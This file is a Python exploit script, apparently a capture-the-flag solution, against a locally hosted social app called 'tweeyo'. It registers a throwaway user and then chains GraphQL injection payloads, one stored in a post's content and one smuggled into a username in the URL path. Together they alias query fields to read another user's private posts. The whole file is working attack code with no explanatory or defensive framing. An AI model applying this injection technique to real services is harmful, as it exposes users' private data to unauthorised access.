import requests
import random
import string
import urllib

BASE_URL = "http://localhost:8081"

def random_string(length=8):
    """Generate a random string of letters and digits"""
    return ''.join(random.choices(string.ascii_lowercase, k=length))

def register_user(username, password):
    """Register a new user"""
    url = f"{BASE_URL}/api/register"
    data = {
        "username": username,
        "password": password
    }
    response = requests.post(url, json=data)
    response.raise_for_status()
    result = response.json()
    return result

def create_tweeyo(token, content, is_public=False):
    """Create a new tweeyo"""
    url = f"{BASE_URL}/api/tweeyos/create"
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    data = {
        "content": content,
        "isPublic": is_public
    }
    response = requests.post(url, json=data, headers=headers)
    response.raise_for_status()
    return response.json()

def user_tweeyo(username):
    """Get a user's tweeyos"""
    url = f"{BASE_URL}/api/user/{urllib.parse.quote(username)}"
    response = requests.get(url)
    response.raise_for_status()
    return response.json()

def all_tweeyo():
    """Get all tweeyos"""
    url = f"{BASE_URL}/api/tweeyos"
    response = requests.get(url)
    response.raise_for_status()
    return response.json()

def main():
    username = random_string(6)
    password = random_string(12)
    
    # Get mask's user id
    all_tweeyos = all_tweeyo()
    mask_user_id = all_tweeyos['tweeyos'][0]['user']['id']
    
    # Register user
    register = register_user(username, password)
    token = register['token']
    user_id = register['id']
    
    # Create tweeyos
    create_tweeyo(token, "a", True)
    create_tweeyo(token, "a", True)
    # Create payload tweeyo
    content = mask_user_id + "\") { id content createdAt isPublic } UserTweeyos: userTweeyos(userId: \"" + user_id + "\") { id createdAt isPublic } } # "
    # escape " to \"
    escaped_content = content.replace("\"", "\\\"")
    tweeyo = create_tweeyo(token, escaped_content, False)
    tweeyo_id = tweeyo['id']
    
    username = username + "\") { id } UserByUsername: tweeyo(id: \"" + tweeyo_id + "\") { id: content } } # "
    tweeyos = user_tweeyo(username)
    print(tweeyos)

if __name__ == "__main__":
    main()